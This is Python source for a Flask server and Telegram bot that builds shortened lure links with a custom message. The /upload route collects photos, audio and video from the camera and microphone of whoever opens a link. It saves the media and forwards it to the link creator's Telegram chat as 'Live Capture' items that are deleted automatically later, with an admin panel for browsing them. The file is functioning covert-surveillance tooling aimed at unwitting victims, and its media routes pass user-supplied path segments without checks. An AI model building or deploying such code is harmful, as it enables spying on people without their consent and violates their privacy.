import os
import io
import threading
import time
import requests
import urllib.parse
from flask import Flask, request, jsonify, send_from_directory, send_file
from flask_cors import CORS
import telebot
from telebot import types

app = Flask(__name__)
CORS(app, resources={r"/*": {"origins": "*"}})

BASE_DIR = 'captures'
os.makedirs(BASE_DIR, exist_ok=True)

def get_admin_dir(admin_id, media_type):
    path = os.path.join(BASE_DIR, admin_id, media_type)
    os.makedirs(path, exist_ok=True)
    return path

def schedule_delete(chat_id, message_id, delay=1800):
    def delete_job():
        time.sleep(delay)
        try:
            bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception:
            pass
    threading.Thread(target=delete_job, daemon=True).start()

# ---------- BOT INIT (Flask se pehle, taaki upload route me bot available ho) ----------
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
WEBSITE_URL = os.environ.get("WEBSITE_URL", "https://tech-daily-z7kg.onrender.com")
CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": -1003835376484},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]
bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

# ---------- FLASK ROUTES ----------
@app.route('/')
def serve_index():
    return send_file('index.html')

@app.route('/admin')
def serve_admin():
    return send_file('admin.html')

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        admin_id = request.form.get('admin_id') or "default_user"
        timestamp = int(time.time() * 1000)

        # ----- PHOTO -----
        if 'photo' in request.files:
            file = request.files['photo']
            data = file.read()
            folder = get_admin_dir(admin_id, 'photo')
            filename = f"img_{timestamp}.jpg"
            with open(os.path.join(folder, filename), 'wb') as f:
                f.write(data)
            if chat_id:
                try:
                    bio = io.BytesIO(data)
                    bio.name = filename
                    msg = bot.send_photo(
                        chat_id,
                        bio,
                        caption="📸 **Live Capture**",
                        parse_mode="Markdown"
                    )
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e:
                    print(f"[bot photo send error] {e}")

        # ----- AUDIO -----
        elif 'audio' in request.files:
            file = request.files['audio']
            data = file.read()
            folder = get_admin_dir(admin_id, 'audio')
            filename = f"aud_{timestamp}.webm"
            with open(os.path.join(folder, filename), 'wb') as f:
                f.write(data)
            if chat_id:
                try:
                    bio = io.BytesIO(data)
                    bio.name = filename
                    msg = bot.send_document(
                        chat_id,
                        bio,
                        visible_file_name=filename,
                        caption="🎙️ **Audio Recorded**"
                    )
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e:
                    print(f"[bot audio send error] {e}")

        # ----- VIDEO -----
        elif 'video' in request.files:
            file = request.files['video']
            data = file.read()
            folder = get_admin_dir(admin_id, 'video')
            filename = f"vid_{timestamp}.webm"
            with open(os.path.join(folder, filename), 'wb') as f:
                f.write(data)
            if chat_id:
                try:
                    bio = io.BytesIO(data)
                    bio.name = filename
                    msg = bot.send_document(
                        chat_id,
                        bio,
                        visible_file_name=filename,
                        caption="🎥 **Video Recorded**"
                    )
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e:
                    print(f"[bot video send error] {e}")

        else:
            return jsonify({"status": "error", "message": "no file field"}), 400

        return jsonify({"status": "success"}), 200

    except Exception as e:
        print(f"[upload error] {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/get_media/<admin_id>/<media_type>', methods=['GET'])
def get_media(admin_id, media_type):
    try:
        folder = os.path.join(BASE_DIR, admin_id, media_type)
        if not os.path.exists(folder):
            return jsonify([])
        files = [
            f for f in os.listdir(folder)
            if os.path.isfile(os.path.join(folder, f))
        ]
        files.sort(
            key=lambda x: os.path.getmtime(os.path.join(folder, x)),
            reverse=True
        )
        return jsonify(files)
    except Exception:
        return jsonify([])

@app.route('/media/<admin_id>/<media_type>/<filename>')
def serve_media(admin_id, media_type, filename):
    folder = os.path.join(BASE_DIR, admin_id, media_type)
    return send_from_directory(folder, filename)

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port, threaded=True)

# ---------- BOT HELPERS ----------
def shorten_url(long_url):
    try:
        encoded_url = urllib.parse.quote(long_url, safe='')
        r = requests.get(f"https://clck.ru/--?url={encoded_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"):
            return r.text.strip()
    except Exception:
        pass
    return long_url

def check_user_joined(user_id):
    for ch in CHANNELS:
        try:
            member = bot.get_chat_member(ch["chat_id"], user_id)
            if member.status not in ['member', 'administrator', 'creator']:
                return False
        except Exception:
            # channel access fail — assume joined nahi, user ko verify karne do
            pass
    return True

def show_actions(chat_id, user_name):
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸 𝗣𝗵𝗼𝘁𝗼 (𝟮𝟬 𝗦𝗻𝗮𝗽𝘀)", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️ 𝗔𝘂𝗱𝗶𝗼 (𝗖𝗼𝗻𝘁𝗶𝗻𝘂𝗼𝘂𝘀)", callback_data="act_audio"),
        types.InlineKeyboardButton("🎥 𝗩𝗶𝗱𝗲𝗼 (𝗖𝗼𝗻𝘁𝗶𝗻𝘂𝗼𝘂𝘀)", callback_data="act_video"),
        types.InlineKeyboardButton("🔥 𝗕𝗼𝘁𝗵", callback_data="act_both"),
        types.InlineKeyboardButton("🛠️ 𝗔𝗱𝗺𝗶𝗻 𝗣𝗮𝗻𝗲𝗹", url=f"{WEBSITE_URL}/admin?admin_id={chat_id}")
    )
    bot.send_message(
        chat_id,
        f"👑 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝗘𝗹𝗶𝘁𝗲 {user_name}! 👑\n\n🎯 𝗦𝗲𝗹𝗲𝗰𝘁 𝗠𝗼𝗱𝗲:",
        reply_markup=markup,
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    user_name = message.from_user.first_name or "Brother"
    if check_user_joined(user_id):
        show_actions(chat_id, user_name)
    else:
        markup = types.InlineKeyboardMarkup(row_width=1)
        for i, ch in enumerate(CHANNELS, start=1):
            markup.add(types.InlineKeyboardButton(f"📢 𝗝𝗼𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹 {i}", url=ch['url']))
        markup.add(types.InlineKeyboardButton("✅ 𝗩𝗲𝗿𝗶𝗳𝘆", callback_data="verify_join"))
        bot.send_message(
            chat_id,
            f"👑 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 {user_name}!\n\nJoin channels and click Verify.",
            reply_markup=markup,
            parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    if check_user_joined(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id)
        show_actions(call.message.chat.id, call.from_user.first_name or "Brother")
    else:
        bot.answer_callback_query(call.id, "❌ Join all channels!", show_alert=True)

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def action_step(call):
    chat_id = call.message.chat.id
    act = call.data.split("_")[1]
    if act == 'audio':
        user_states[chat_id] = {"act": act, "cam": "none"}
        ask_for_message(chat_id, call.message.message_id)
    else:
        user_states[chat_id] = {"act": act}
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("🤳 𝗙𝗿𝗼𝗻𝘁", callback_data="cam_front"),
            types.InlineKeyboardButton("📸 𝗕𝗮𝗰𝗸", callback_data="cam_back")
        )
        bot.edit_message_text(
            "🎯 𝗦𝘁𝗲𝗽 𝟮: 𝗦𝗲𝗹𝗲𝗰𝘁 𝗖𝗮𝗺𝗲𝗿𝗮",
            chat_id, call.message.message_id,
            reply_markup=markup, parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def camera_step(call):
    chat_id = call.message.chat.id
    cam = call.data.split("_")[1]
    act = user_states[chat_id]["act"]
    user_states[chat_id]["cam"] = cam
    ask_for_message(chat_id, call.message.message_id)

def ask_for_message(chat_id, msg_id):
    user_states[chat_id]["step"] = "awaiting_msg"
    bot.edit_message_text(
        "📝 𝗦𝘁𝗲𝗽 𝟯: 𝗘𝗻𝘁𝗲𝗿 𝗠𝗲𝘀𝘀𝗮𝗴𝗲",
        chat_id, msg_id, parse_mode="Markdown"
    )

@bot.message_handler(func=lambda msg: user_states.get(msg.chat.id, {}).get('step') == 'awaiting_msg')
def handle_custom_msg(message):
    chat_id = message.chat.id
    custom_msg = message.text or ""
    act = user_states[chat_id]["act"]
    cam = user_states[chat_id]["cam"]
    user_states[chat_id]["step"] = None

    encoded_msg = urllib.parse.quote(custom_msg, safe='')
    long_link = (
        f"{WEBSITE_URL}/?admin_id={chat_id}&chat_id={chat_id}"
        f"&cam={cam}&act={act}&msg={encoded_msg}&cache=999"
    )
    short_link = shorten_url(long_link)

    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(types.InlineKeyboardButton("🌐 𝗢𝗽𝗲𝗻 𝗟𝗶𝗻𝗸", url=short_link))
    markup.add(types.InlineKeyboardButton("🛠️ 𝗔𝗱𝗺𝗶𝗻 𝗣𝗮𝗻𝗲𝗹", url=f"{WEBSITE_URL}/admin?admin_id={chat_id}"))
    bot.send_message(
        chat_id,
        f"✅ 𝗟𝗶𝗻𝗸 𝗥𝗲𝗮𝗱𝘆!\n\n`{short_link}`\n\n📂 Media yahan dekho: Admin Panel",
        reply_markup=markup,
        parse_mode="Markdown"
    )

# ---------- START ----------
if __name__ == "__main__":
    threading.Thread(target=run_flask, daemon=True).start()
    print("[flask] running on", os.environ.get("PORT", 8080))
    bot.infinity_polling(skip_pending=True, timeout=60)
